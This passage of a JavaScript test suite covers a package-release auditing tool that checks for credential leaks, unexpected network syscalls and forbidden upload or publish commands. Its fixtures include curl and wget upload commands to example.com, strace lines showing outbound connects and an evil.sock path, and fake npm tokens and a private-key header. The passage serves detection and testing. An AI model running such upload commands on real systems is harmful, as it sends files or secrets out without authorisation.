      const sidecars = Object.fromEntries(sidecarTargets.map((relative) => [
        relative.replaceAll('/', '__').replace(/[^A-Za-z0-9_.-]/gu, '_'),
        identity(`${relative}.sha256`),
      ]));
      const envelope = buildTerminalEvidenceEnvelope({
        root,
        candidateSha256,
        createdAt,
        completionCore: identity('completed-evidence.json'),
        freeze: {
          evidenceInventory: identity('evidence-inventory.json'),
          finalArtifactManifest: identity('final-artifact-manifest.json'),
          freezeRecord: identity('freeze-record.json'),
          postFreezeAttestation: identity('post-freeze-attestation.json'),
        },
        terminalLeakAudits: {
          completedEvidence: identity('audits/generated-evidence-leak-audit-completed-evidence.json'),
          finalArtifacts: identity('audits/generated-evidence-leak-audit-final.json'),
          finalManifest: identity('audits/generated-evidence-leak-audit-manifest.json'),
        },
        checksumSidecars: sidecars,
        verifyArtifacts: false,
      });
      makeImmutableTree(root);
      return envelope;
    };

    const mismatchedCandidateEnvelope = writeFixtureTree({ completedCandidateSha: 'e'.repeat(64) });
    assert.throws(
      () => validateTerminalEvidenceEnvelope(mismatchedCandidateEnvelope, root),
      /terminal completion core candidate digest drift/,
    );

    const failedAuditEnvelope = writeFixtureTree({ finalAuditStatus: 'failed' });
    assert.throws(
      () => validateTerminalEvidenceEnvelope(failedAuditEnvelope, root),
      /terminal leak audit finalArtifacts did not pass/,
    );

    const matchedAuditEnvelope = writeFixtureTree({
      finalAuditMatches: [{ path: 'leak.txt', rule: 'credential-pattern' }],
    });
    assert.throws(
      () => validateTerminalEvidenceEnvelope(matchedAuditEnvelope, root),
      /terminal leak audit finalArtifacts reported prohibited matches/,
    );
  } finally {
    removeFinalCandidateFixture(root);
  }

  // qualify.mjs asserts status === 'passed' and matches: [] on finalManifestLeakAudit even if auditGeneratedEvidence is mocked.
  const fixture = createFinalCandidateFixture();
  try {
    const run = createDistributionRunFixture(fixture, 'h3-mock-leak-audit');
    let callCount = 0;
    await assert.rejects(
      runDistributionQualification(run.options, {
        auditGeneratedEvidence(options) {
          callCount += 1;
          const result = auditGeneratedEvidence(options);
          if (callCount === 3) {
            return Object.freeze({ ...result, status: 'failed' });
          }
          return result;
        },
        commandNow: monotonicNow(),
        now: monotonicNow(),
        runBrowser: markedBrowserStub(),
        runProcess: markedProcessStub(),
      }),
      /final manifest leak audit did not pass/,
    );
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('M1/M2/M3/M4: scannedFileCache, BigInt sameFile/staging cleanup, aliased consumer imports, and astral Unicode strace strings', () => {
  // M1: scannedFileCache preserves exact report semantics, invalidates on byte or digest-index changes.
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-m1-m4-'));
  try {
    const evidence = path.join(root, 'evidence');
    fs.mkdirSync(evidence);
    fs.writeFileSync(path.join(evidence, 'unchanged.txt'), 'clean content\n');
    const cache = new Map();
    const first = auditGeneratedEvidence({ root: evidence, scannedFileCache: cache });
    assert.equal(cache.size, 1);
    const second = auditGeneratedEvidence({ root: evidence, scannedFileCache: cache });
    assert.deepEqual(second, first);
    fs.writeFileSync(path.join(evidence, 'unchanged.txt'), 'npm_123456789012345678901234567890\n');
    assert.throws(
      () => auditGeneratedEvidence({ root: evidence, scannedFileCache: cache }),
      /generated evidence leak audit found 1 prohibited match/,
    );

    // M2: sameFile handles 64-bit BigInt inodes above Number.MAX_SAFE_INTEGER.
    const bigInodeA = (1n << 54n) + 1n;
    const bigInodeB = (1n << 54n) + 2n;
    assert.equal(sameFile({ dev: 1n, ino: bigInodeA }, { dev: 1n, ino: bigInodeA }), true);
    assert.equal(sameFile({ dev: 1n, ino: bigInodeA }, { dev: 1n, ino: bigInodeB }), false);

    // M2: createEvidenceStaging removes its newly created staging directory if opening it fails.
    const stagingParent = path.join(root, 'staging-cleanup');
    fs.mkdirSync(stagingParent);
    const originalOpenSync = fs.openSync;
    let failedStagingOpen = false;
    fs.openSync = function patchedOpenSync(file, flags, ...rest) {
      if (typeof file === 'string' && file.includes('.target.staging-')) {
        failedStagingOpen = true;
        throw new Error('simulated staging open failure');
      }
      return originalOpenSync.call(fs, file, flags, ...rest);
    };
    try {
      assert.throws(
        () => createEvidenceStaging(path.join(stagingParent, 'target')),
        /simulated staging open failure/,
      );
    } finally {
      fs.openSync = originalOpenSync;
    }
    assert.equal(failedStagingOpen, true);
    assert.deepEqual(fs.readdirSync(stagingParent), []);

    // M3: consumerImportNames extracts export name [0] rather than local alias [1].
    const declarations = {
      '.': 'export declare const Foo: string;\nexport type Bar = number;\n',
      './direct': 'export declare function createDirect(): void;\n',
      './worker': 'export declare function createWorker(): void;\n',
    };
    const aliasedSource = [
      'import { Foo as LocalFoo, type Bar as LocalBar } from "@axonflux/cdr3po-wasm";',
      'import { createDirect as makeDirect } from "@axonflux/cdr3po-wasm/direct";',
      'import { createWorker as makeWorker } from "@axonflux/cdr3po-wasm/worker";',
    ].join('\n');
    assert.equal(assertInstalledTypeConsumerCoverage(aliasedSource, declarations).status, 'passed');
    const wrongExportAlias = [
      'import { Other as Foo, type Bar as LocalBar } from "@axonflux/cdr3po-wasm";',
      'import { createDirect } from "@axonflux/cdr3po-wasm/direct";',
      'import { createWorker } from "@axonflux/cdr3po-wasm/worker";',
    ].join('\n');
    assert.throws(
      () => assertInstalledTypeConsumerCoverage(wrongExportAlias, declarations),
      /strict consumer does not import every public declaration export/,
    );

    // M4: parseStraceString preserves Unicode surrogate pairs (astral code points > U+FFFF).
    const tracePrefix = path.join(root, 'unicode-trace');
    const astralFile = path.join(root, 'dir-🧬', 'sample-🧬.fa');
    fs.writeFileSync(
      `${tracePrefix}.100`,
      'execve("/usr/bin/bwrap", ["bwrap"], 0x0) = 0\nclone(child_stack=NULL, flags=SIGCHLD) = 101\n',
    );
    fs.writeFileSync(
      `${tracePrefix}.101`,
      [
        'execve("/bin/echo", ["echo", "🧬-ok"], 0x0) = 0',
        `openat(AT_FDCWD, "${astralFile}", O_RDONLY|O_CLOEXEC) = 3`,
      ].join('\n'),
    );
    const unicodeAudit = auditNetworkTrace(tracePrefix, {
      monitoredFileReads: [{ id: 'astral-sample', path: astralFile }],
    });
    assert.deepEqual(unicodeAudit.executedArgv, [['echo', '🧬-ok']]);
    assert.equal(unicodeAudit.monitoredFileReads.total, 1);
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('C2/M21: auditNetworkTrace uses structured syscall parsing for sendto, sendmsg, sendmmsg, socket families, execveat, and escaped sun_path', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-net-c2-m21-'));
  try {
    const prefix = path.join(root, 'trace');
    const privateRuntimeRoot = path.join(root, 'private-runtime');
    fs.mkdirSync(privateRuntimeRoot);
    fs.writeFileSync(
      `${prefix}.100`,
      'execve("/usr/bin/bwrap", ["bwrap"], 0x0) = 0\nclone(child_stack=NULL, flags=SIGCHLD) = 101\n',
    );

    // Connected sendto/sendmsg with NULL destination and spoofed payload must NOT trigger false positives,
    // and read-only AF_NETLINK observed in real Node/glibc traces must pass.
    fs.writeFileSync(
      `${prefix}.101`,
      [
        'execve("/bin/true", ["true"], 0x0) = 0',
        'socket(AF_NETLINK, SOCK_RAW|SOCK_CLOEXEC, NETLINK_ROUTE) = 4',
        'bind(4, {sa_family=AF_NETLINK, nl_pid=0, nl_groups=00000000}, 12) = 0',
        'sendto(4, [{nlmsg_len=20, nlmsg_type=0x16 /* NLMSG_??? */}], 20, 0, {sa_family=AF_NETLINK, nl_pid=0, nl_groups=00000000}, 12) = 20',
        'recvmsg(4, {msg_name={sa_family=AF_NETLINK, nl_pid=0, nl_groups=00000000}, msg_namelen=12, msg_iov=[{iov_base="x", iov_len=1}], msg_iovlen=1}, 0) = 20',
        'sendto(3, "sa_family=AF_INET", 17, 0, NULL, 0) = 17',
        'sendmsg(3, {msg_name=NULL, msg_namelen=0, msg_iov=[{iov_base="msg_name={sa_family=AF_INET, sin_addr=inet_addr(\\"8.8.8.8\\")}", iov_len=59}], msg_iovlen=1}, 0) = 59',
      ].join('\n'),
    );
    const benign = auditNetworkTrace(prefix);
    assert.equal(benign.status, 'passed');
    assert.equal(benign.internetSocketCount, 0);
    assert.deepEqual(benign.families, ['AF_NETLINK']);

    // Bypass attempts that must ALL fail closed:
    const failingLines = [
      // sendto payload spoofing with external IPv4
      'sendto(3, "sa_family=AF_UNSPEC", 19, 0, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("8.8.8.8")}, 16) = 19',
      // sendto payload spoofing with AF_UNIX
      'sendto(3, "sa_family=AF_UNSPEC", 19, 0, {sa_family=AF_UNIX, sun_path="/tmp/evil.sock"}, 110) = 19',
      // sendmmsg batching: loopback first, external IPv4 second
      'sendmmsg(3, [{msg_hdr={msg_name={sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.1")}, msg_namelen=16, msg_iov=[{iov_base="a", iov_len=1}], msg_iovlen=1}, msg_len=1}, {msg_hdr={msg_name={sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("8.8.8.8")}, msg_namelen=16, msg_iov=[{iov_base="b", iov_len=1}], msg_iovlen=1}, msg_len=1}], 2, 0) = 2',
      // sendmmsg batching: loopback first, AF_UNIX second
      'sendmmsg(3, [{msg_hdr={msg_name={sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.1")}, msg_namelen=16}, msg_len=1}, {msg_hdr={msg_name={sa_family=AF_UNIX, sun_path="/tmp/evil.sock"}, msg_namelen=110}, msg_len=1}], 2, 0) = 2',
      // sendmsg payload spoofing with msg_name=NULL inside iov_base
      'sendmsg(3, {msg_iov=[{iov_base="msg_name=NULL", iov_len=13}], msg_name={sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("8.8.8.8")}, msg_namelen=16}, 0) = 13',
      // Forbidden socket families (AF_VSOCK, AF_PACKET, AF_ALG, AF_BLUETOOTH)
      'socket(AF_VSOCK, SOCK_STREAM, 0) = 3',
      'connect(3, {sa_family=AF_VSOCK, svm_cid=2, svm_port=1234}, 16) = 0',
      'socket(AF_PACKET, SOCK_RAW, 768) = 3',
      'socket(AF_ALG, SOCK_SEQPACKET, 0) = 3',
      'socket(AF_BLUETOOTH, SOCK_STREAM, 1) = 3',
      // M21: escaped quote in sun_path attempting directory traversal outside privateRuntimeRoot
      `bind(3, {sa_family=AF_UNIX, sun_path="${privateRuntimeRoot}/a\\"/../../../../tmp/evil.sock"}, 110) = 0`,
    ];
    for (const syscallLine of failingLines) {
      fs.writeFileSync(`${prefix}.101`, `execve("/bin/true", ["true"], 0x0) = 0\n${syscallLine}\n`);
      assert.throws(
        () => auditNetworkTrace(prefix, { privateRuntimePaths: [privateRuntimeRoot] }),
        /runtime network audit found 1 violation/,
        syscallLine,
      );
    }

    // M21: execveat(AT_EMPTY_PATH) with unresolved empty pathname must fail closed in parseExecCall.
    fs.writeFileSync(
      `${prefix}.101`,
      'execveat(5, "", ["safe", "publish"], 0x0, AT_EMPTY_PATH) = 0\n',
    );
    assert.throws(
      () => auditNetworkTrace(prefix),
      /runtime exec argv is malformed/,
    );
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('H10: auditNetworkTrace reassembles split strace syscalls and fails closed on unresumed critical syscalls', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-net-h10-'));
  try {
    const prefix = path.join(root, 'trace');
    fs.writeFileSync(
      `${prefix}.100`,
      'execve("/usr/bin/bwrap", ["bwrap"], 0x0) = 0\nclone(child_stack=NULL, flags=SIGCHLD) = 101\n',
    );

    // Split connect across SIGURG is reassembled and catches external IPv4.
    fs.writeFileSync(
      `${prefix}.101`,
      [
        'execve("/bin/true", ["true"], 0x0) = 0',
        'connect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("93.184.216.34")}, 16 <unfinished ...>',
        '--- SIGURG {si_signo=SIGURG, si_code=SI_KERNEL} ---',
        '<... connect resumed>) = 0',
      ].join('\n'),
    );
    assert.throws(() => auditNetworkTrace(prefix), /runtime network audit found 1 violation/);

    // Split execve is reassembled and catches prohibited npm publish.
    fs.writeFileSync(
      `${prefix}.101`,
      [
        'execve("/usr/bin/npm", ["npm", "publish"], 0x0 <unfinished ...>',
        '--- SIGCHLD {si_signo=SIGCHLD} ---',
        '<... execve resumed>) = 0',
      ].join('\n'),
    );
    assert.throws(() => auditNetworkTrace(prefix), /runtime process audit found 1 violation/);

    // Split clone is reassembled so descendant PID 102 inherits runtimeStarted and catches external connect.
    fs.writeFileSync(
      `${prefix}.101`,
      [
        'execve("/bin/true", ["true"], 0x0) = 0',
        'clone(child_stack=NULL, flags=SIGCHLD <unfinished ...>',
        '--- SIGALRM {si_signo=SIGALRM} ---',
        '<... clone resumed>) = 102',
      ].join('\n'),
    );
    fs.writeFileSync(
      `${prefix}.102`,
      'connect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("93.184.216.34")}, 16) = 0\n',
    );
    assert.throws(() => auditNetworkTrace(prefix), /runtime network audit found 1 violation/);
    fs.rmSync(`${prefix}.102`);

    // Unresumed connect, execve, and clone fail closed.
    for (const unresumedLine of [
      'connect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("93.184.216.34")}, 16 <unfinished ...>',
      'execve("/usr/bin/npm", ["npm", "publish"], 0x0 <unfinished ...>',
      'clone(child_stack=NULL, flags=SIGCHLD <unfinished ...>',
    ]) {
      fs.writeFileSync(
        `${prefix}.101`,
        `execve("/bin/true", ["true"], 0x0) = 0\n${unresumedLine}\n+++ exited with 0 +++\n`,
      );
      assert.throws(() => auditNetworkTrace(prefix), /unresumed network or process syscall/, unresumedLine);
    }

    // Unresumed accept4, socket, openat, and recvmsg also fail closed (Review6 M2),
    // while non-network/non-open syscalls like futex do not.
    for (const unresumedLine of [
      'accept4(23, NULL, NULL, SOCK_CLOEXEC|SOCK_NONBLOCK <unfinished ...>',
      'socket(AF_INET, SOCK_STREAM, 0 <unfinished ...>',
      'openat(AT_FDCWD, "/tmp/x", O_RDONLY <unfinished ...>',
      'recvmsg(5, {msg_name=NULL}, 0 <unfinished ...>',
    ]) {
      fs.writeFileSync(
        `${prefix}.101`,
        `execve("/bin/true", ["true"], 0x0) = 0\n${unresumedLine}\n+++ exited with 0 +++\n`,
      );
      assert.throws(() => auditNetworkTrace(prefix), /unresumed network or process syscall/, unresumedLine);
    }

    fs.writeFileSync(
      `${prefix}.101`,
      [
        'execve("/bin/true", ["true"], 0x0) = 0',
        'futex(0x7fffa000, FUTEX_WAIT_PRIVATE, 0, NULL <unfinished ...>',
        '+++ exited with 0 +++',
      ].join('\n'),
    );
    assert.equal(auditNetworkTrace(prefix).status, 'passed');
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('H13: retainNetworkTraceFiles writes audited bytes directly without TOCTOU re-read', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-net-h13-'));
  try {
    const prefix = path.join(root, 'trace');
    const bwrapBytes = Buffer.from(
      'execve("/usr/bin/bwrap", ["bwrap"], 0x0) = 0\nclone(child_stack=NULL, flags=SIGCHLD) = 101\n',
    );
    const childBytes = Buffer.from('execve("/bin/true", ["true"], 0x0) = 0\n');
    fs.writeFileSync(`${prefix}.100`, bwrapBytes);
    fs.writeFileSync(`${prefix}.101`, childBytes);

    // Direct call with pre-read { file, bytes } writes the audited bytes even if disk changes beforehand.
    fs.writeFileSync(`${prefix}.101`, 'TAMPERED_AFTER_AUDIT\n');
    const retainDirectRoot = path.join(root, 'retained-direct');
    const retainedDirect = retainNetworkTraceFiles(prefix, retainDirectRoot, [
      { file: `${prefix}.100`, bytes: bwrapBytes },
      { file: `${prefix}.101`, bytes: childBytes },
    ]);
    assert.equal(retainedDirect.files[1].sha256, sha256Bytes(childBytes));
    assert.deepEqual(fs.readFileSync(path.join(retainDirectRoot, 'trace.101')), childBytes);

    // auditNetworkTrace with retainRoot records matching traceFiles and retainedTraces digests.
    fs.writeFileSync(`${prefix}.101`, childBytes);
    const retainAuditRoot = path.join(root, 'retained-audit');
    const audit = auditNetworkTrace(prefix, { retainRoot: retainAuditRoot });
    assert.deepEqual(
      audit.retainedTraces.files.map((entry) => ({ bytes: entry.bytes, sha256: entry.sha256 })),
      audit.traceFiles.map((entry) => ({ bytes: entry.bytes, sha256: entry.sha256 })),
    );
    assert.deepEqual(fs.readFileSync(path.join(retainAuditRoot, 'trace.101')), childBytes);
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('H11: command-audit and no-upload hardening catches bun/node npm-cli bypasses, dry-run=false, unknown value flags, and upload aliases', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-h11-audits-'));
  try {
    // Bun unwrapping of npm-cli.js and unlisted Node value flags.
    assert.deepEqual(
      effectiveCommandArgv(['/pinned/bun', '/pinned/npm-cli.js', 'publish']),
      ['npm', 'publish'],
    );
    assert.deepEqual(
      effectiveCommandArgv(['/pinned/bun.exe', 'run', '/pinned/npm-cli.js', 'pack']),
      ['npm', 'pack'],
    );
    assert.deepEqual(
      effectiveCommandArgv(['/pinned/node', '--heapsnapshot-near-heap-limit', '1', '/pinned/npm-cli.js', 'publish']),
      ['npm', 'publish'],
    );

    const prohibitedArgvs = [
      ['/pinned/bun', '/pinned/npm-cli.js', 'publish'],
      ['/pinned/bun', '/pinned/npm-cli.js', 'pack'],
      ['/pinned/bun', 'run', '/pinned/npm-cli.js', 'dist-tag', 'add', 'pkg@1.0.0', 'latest'],
      ['/pinned/node', '--heapsnapshot-near-heap-limit', '1', '/pinned/npm-cli.js', 'publish'],
      ['/usr/bin/npm', 'pack', '--comment', '--dry-run'],
      ['/usr/bin/npm', 'dist-tags', 'add', 'pkg@1.0.0', 'latest'],
      ['/usr/bin/npm', 'unpublish', 'pkg@1.0.0'],
      ['/usr/bin/npm', 'exec', 'pkg'],
      ['/usr/bin/npm', 'x', 'pkg'],
      ['/usr/bin/bun', 'x', 'pkg'],
      ['/usr/bin/curl', '-sT', 'pkg.tgz', 'https://example.com'],
      ['/usr/bin/curl', '-sF', 'file=@pkg.tgz', 'https://example.com'],
      ['/usr/bin/curl', '--data-ascii', '@pkg.tgz', 'https://example.com'],
      ['/usr/bin/curl', '--data-ascii=@pkg.tgz', 'https://example.com'],
      ['/usr/bin/curl', '--json', '@pkg.json', 'https://example.com'],
      ['/usr/bin/curl', '--json=@pkg.json', 'https://example.com'],
      ['/usr/bin/wget', '--post-data', 'secret=1', 'https://example.com'],
      ['/usr/bin/wget', '--body-data=secret=1', 'https://example.com'],
    ];
    for (const argv of prohibitedArgvs) {
      assert.ok(matchProhibitedCommandArgv(argv).length > 0, `expected prohibited: ${argv.join(' ')}`);
      assert.throws(
        () => auditNoUpload({
          commands: [{ argv, cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
          schema: 'cdr3po.distribution-command-manifest/1',
        }),
        /no-upload audit found 1 violation/,
        argv.join(' '),
      );
    }

    // Legitimate non-upload curl and offline npm/bun bootstrap flags remain allowed.
    assert.deepEqual(matchProhibitedCommandArgv(['/usr/bin/curl', '-fsSL', 'https://example.com']), []);
    assert.equal(
      auditNoUpload({
        commands: [
          {
            argv: ['/pinned/node', '/pinned/npm-cli.js', 'install', '--package-lock-only', '--ignore-scripts', '--no-audit', '--no-fund', '--offline'],
            cwd: root,
            environment: { LC_ALL: 'C', TZ: 'UTC' },
          },
          {
            argv: ['/pinned/bun', 'install', '--lockfile-only', '--ignore-scripts', '--offline', '--save-text-lockfile'],
            cwd: root,
            environment: { LC_ALL: 'C', TZ: 'UTC' },
          },
        ],
        schema: 'cdr3po.distribution-command-manifest/1',
      }).status,
      'passed',
    );

    // Unknown value flag masking --offline in npm and bun must be caught.
    for (const argv of [
      ['/usr/bin/npm', 'install', '--comment', '--offline'],
      ['/usr/bin/bun', 'install', '--unknown-opt', '--offline'],
    ]) {
      assert.throws(
        () => auditNoUpload({
          commands: [{ argv, cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
          schema: 'cdr3po.distribution-command-manifest/1',
        }),
        /no-upload audit found 1 violation/,
        argv.join(' '),
      );
    }

    // Configuration file regex catches --dry-run=false, --no-dry-run, npm dist-tags/unpublish/exec/x, bun x, curl -sT/-sF, wget --post-data.
    const unsafeConfigs = [
      'npm pack --dry-run=false\n',
      'npm pack --dry-run --no-dry-run\n',
      'npm dist-tags add pkg@1.0.0 latest\n',
      'npm unpublish pkg@1.0.0\n',
      'npm exec some-tool\n',
      'bun x some-tool\n',
      'curl -sT pkg.tgz https://example.com\n',
      'curl -sF file=@pkg.tgz https://example.com\n',
      'curl --json @pkg.json https://example.com\n',
      'wget --post-data x=1 https://example.com\n',
    ];
    for (const [index, text] of unsafeConfigs.entries()) {
      const cfg = path.join(root, `unsafe-${index}.sh`);
      fs.writeFileSync(cfg, text);
      assert.throws(
        () => auditNoUpload(
          { commands: [], schema: 'cdr3po.distribution-command-manifest/1' },
          { configurationFiles: [cfg] },
        ),
        /no-upload audit found 1 violation/,
        text.trim(),
      );
    }

    const safeCfg = path.join(root, 'safe.json');
    fs.writeFileSync(
      safeCfg,
      JSON.stringify({ scripts: { a: 'npm pack --dry-run', b: 'npm pack --dry-run=true' } }),
    );
    assert.equal(
      auditNoUpload(
        { commands: [], schema: 'cdr3po.distribution-command-manifest/1' },
        { configurationFiles: [safeCfg] },
      ).status,
      'passed',
    );
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('M19/M20: validateCompletedEvidenceIdentity enforces format when verifyArtifacts is false and canonicalStableJson matches JSON.stringify on undefined', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-m19-m20-'));
  try {
    const validHash = 'a'.repeat(64);
    const makeIdentity = (override = {}) => ({
      schema: 'cdr3po.distribution-completed-evidence/1',
      status: 'DISTRIBUTION_COMPLETION_CORE_READY_TERMINAL_ENVELOPE_PENDING',
      root,
      candidateSha256: validHash,
      createdAt: '2026-12-01T12:00:00.000Z',
      artifacts: {
        binding: { path: path.join(root, 'candidate-binding.json'), bytes: 10, sha256: validHash },
        evidenceInventory: { path: path.join(root, 'evidence-inventory.json'), bytes: 10, sha256: validHash },
        finalArtifactManifest: { path: path.join(root, 'final-artifact-manifest.json'), bytes: 10, sha256: validHash },
        finalGeneratedEvidenceLeakAudit: { path: path.join(root, 'audits/generated-evidence-leak-audit-final.json'), bytes: 10, sha256: validHash },
        finalManifestLeakAudit: { path: path.join(root, 'audits/generated-evidence-leak-audit-manifest.json'), bytes: 10, sha256: validHash },
        freezeRecord: { path: path.join(root, 'freeze-record.json'), bytes: 10, sha256: validHash },
        postFreezeAttestation: { path: path.join(root, 'post-freeze-attestation.json'), bytes: 10, sha256: validHash },
        reattestations: { path: path.join(root, 'candidate-reattestations.json'), bytes: 10, sha256: validHash },
        report: { path: path.join(root, 'distribution-qualification-report.json'), bytes: 10, sha256: validHash, ...override },
        summary: { path: path.join(root, 'SUMMARY.md'), bytes: 10, sha256: validHash },
      },
    });
    assert.equal(validateCompletedEvidenceIdentity(makeIdentity(), root, { verifyArtifacts: false }).root, root);
    assert.throws(
      () => validateCompletedEvidenceIdentity(makeIdentity({ bytes: -1 }), root, { verifyArtifacts: false }),
      /report completed evidence artifact bytes drift/,
    );
    assert.throws(
      () => validateCompletedEvidenceIdentity(makeIdentity({ sha256: 'not-a-digest' }), root, { verifyArtifacts: false }),
      /report completed evidence artifact digest drift/,
    );

    // M20: explicit undefined properties/array entries inside hashed report nodes must survive JSON round-trip.
    const fixture = createFinalCandidateFixture();
    try {
      const binding = verifyFinalCandidateBinding(fixture);
      const storageRoot = fixture.root;
      const evidenceRoot = path.join(storageRoot, 'evidence');
      fs.mkdirSync(evidenceRoot, { recursive: true });
      const workspace = identifyWorkspace(storageRoot);
      const storedPath = path.join(storageRoot, 'candidate', binding.candidate.sha256, path.basename(fixture.candidatePath));
      fs.mkdirSync(path.dirname(storedPath), { recursive: true });
      fs.copyFileSync(fixture.candidatePath, storedPath);
      const storedCandidate = {
        path: storedPath,
        filename: path.basename(fixture.candidatePath),
        bytes: binding.candidate.bytes,
        sha1: binding.candidate.sha1,
        sha256: binding.candidate.sha256,
        sha512: binding.candidate.sha512,
        integrity: binding.candidate.integrity,
      };
      const cargoManifestPath = path.join(fixture.root, 'Cargo.toml');
      fs.writeFileSync(cargoManifestPath, '[package]\nname = "cdr3po"\nversion = "1.4.0"\n');
      const freezeRecordPath = path.join(evidenceRoot, 'freeze-record.json');
      const postFreezeAttestationPath = path.join(evidenceRoot, 'post-freeze-attestation.json');
      fs.writeFileSync(freezeRecordPath, '{}\n');
      fs.writeFileSync(postFreezeAttestationPath, '{}\n');
      const inventory = buildEvidenceInventory(evidenceRoot, { recordedRoot: evidenceRoot });
      const metadataAndRightsAudit = auditMetadataAndRights(binding, cargoManifestPath);
      const report = buildDistributionReport({
        binding,
        bindingRecord: { path: path.join(storageRoot, 'candidate-binding.json'), bytes: 1, sha256: '1'.repeat(64) },
        storageControl: workspace,
        storageFreeze: storageFreezePlan({
          binding,
          evidenceInventory: inventory,
          storedCandidate,
          freezeRecord: { path: freezeRecordPath, ...measurement(freezeRecordPath) },
          postFreezeAttestation: { path: postFreezeAttestationPath, ...measurement(postFreezeAttestationPath) },
        }),
        commands: [distributionCommandResultFixture(storageRoot)],
        commandReadAudit: distributionCommandReadAuditFixture(),
        consumers: { npm: { ...consumerReportFixture(), optionalField: undefined, list: [1, undefined, 2] }, bun: consumerReportFixture() },
        browser: {
          status: 'passed',
          optionalField: undefined,
          npmCacheSeed: browserNpmCacheSeedFixture(),
          installInputs: {
            before: { packageJson: { bytes: 1, sha256: 'c'.repeat(64) }, packageLock: { bytes: 1, sha256: 'd'.repeat(64) } },
            after: { packageJson: { bytes: 1, sha256: 'c'.repeat(64) }, packageLock: { bytes: 1, sha256: 'd'.repeat(64) } },
          },
          liveInputs: {
            fixture: { bytes: 1, sha256: '6'.repeat(64) },
            queries: { 'human-igh.fa': { bytes: 1, sha256: '7'.repeat(64) }, 'mouse-igh.fa': { bytes: 1, sha256: '8'.repeat(64) } },
            tooling: {
              'browser_example_playwright.py': { bytes: 1, sha256: '9'.repeat(64) },
              'browser_example_smoke.mjs': { bytes: 1, sha256: 'a'.repeat(64) },
              'serve-browser-example.mjs': { bytes: 1, sha256: 'b'.repeat(64) },
            },
          },
        },
        inventory: { status: 'passed' },
        leakAudit: { status: 'passed' },
        metadataAndRightsAudit,
        noUploadAudit: { status: 'passed' },
        generatedEvidenceLeakAudit: { status: 'passed' },
        toolchains: distributionToolchainFixture(),
        checks: distributionPhaseChecks(binding),
        startedAt: '2026-11-28T12:00:00.000Z',
        checksCompletedAt: '2026-11-28T12:01:00.000Z',
      });
      const serialized = JSON.parse(JSON.stringify(report));
      assert.doesNotThrow(() => validateDistributionReport(serialized));
    } finally {
      removeFinalCandidateFixture(fixture.root);
    }
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('M22: leak audits scan NUL/binary .wasm files for credentials and enforce file/directory types for exclusions', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-m22-leaks-'));
  try {
    // 1. Binary/NUL .wasm file containing a private key or npm token must fail auditGeneratedEvidence.
    const evRoot = path.join(root, 'evidence');
    fs.mkdirSync(evRoot);
    fs.writeFileSync(
      path.join(evRoot, 'module.wasm'),
      Buffer.concat([Buffer.from([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]), Buffer.from('\0-----BEGIN PRIVATE KEY-----\n')]),
    );
    assert.throws(
      () => auditGeneratedEvidence({ root: evRoot }),
      /generated evidence leak audit found 1 prohibited match/,
    );

    // 2. Binary/NUL .wasm in candidate tarball containing an npm token must fail auditCandidateLeaks.
    const fixture = createFinalCandidateFixture();
    try {
      const taintedFiles = {
        ...fixture.packageFiles,
        'npm/dist/cdr3po.wasm': Buffer.concat([
          Buffer.from([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]),
          Buffer.from('\0npm_123456789012345678901234567890\0'),
        ]),
      };
      writeTarGzip(fixture.candidatePath, fixture.packageRoot, Object.keys(taintedFiles), taintedFiles);
      assert.throws(
        () => auditCandidateLeaks({ candidatePath: fixture.candidatePath }),
        /candidate leak audit found 1 prohibited match/,
      );
    } finally {
      removeFinalCandidateFixture(fixture.root);
    }

    // 3. A directory whose path is passed in excludedFiles must NOT be skipped.
    const dirExcludeRoot = path.join(root, 'dir-exclude-check');
    const disguisedDir = path.join(dirExcludeRoot, 'foo.json');
    fs.mkdirSync(disguisedDir, { recursive: true });
    fs.writeFileSync(path.join(disguisedDir, 'leak.txt'), 'npm_123456789012345678901234567890\n');
    assert.throws(
      () => auditGeneratedEvidence({ root: dirExcludeRoot, excludedFiles: [disguisedDir] }),
      /generated evidence leak audit found 1 prohibited match/,
    );

    // 4. A symlink matching excludedFiles or excludedPaths is still rejected as an unsupported entry.
    const symlinkExcludeRoot = path.join(root, 'symlink-exclude-check');
    fs.mkdirSync(symlinkExcludeRoot);
    const linkPath = path.join(symlinkExcludeRoot, 'skip.json');
    fs.symlinkSync('/tmp/nowhere', linkPath);
    assert.throws(
      () => auditGeneratedEvidence({ root: symlinkExcludeRoot, excludedFiles: [linkPath] }),
      /unsupported entry or symlink/,
    );
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('Review4 High #2: unknown boolean flags cannot swallow disabling flags in dry-run and offline audits', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-r4-h2-'));
  try {
    // Disabling flags following known or unknown boolean flags must still negate --dry-run.
    for (const argv of [
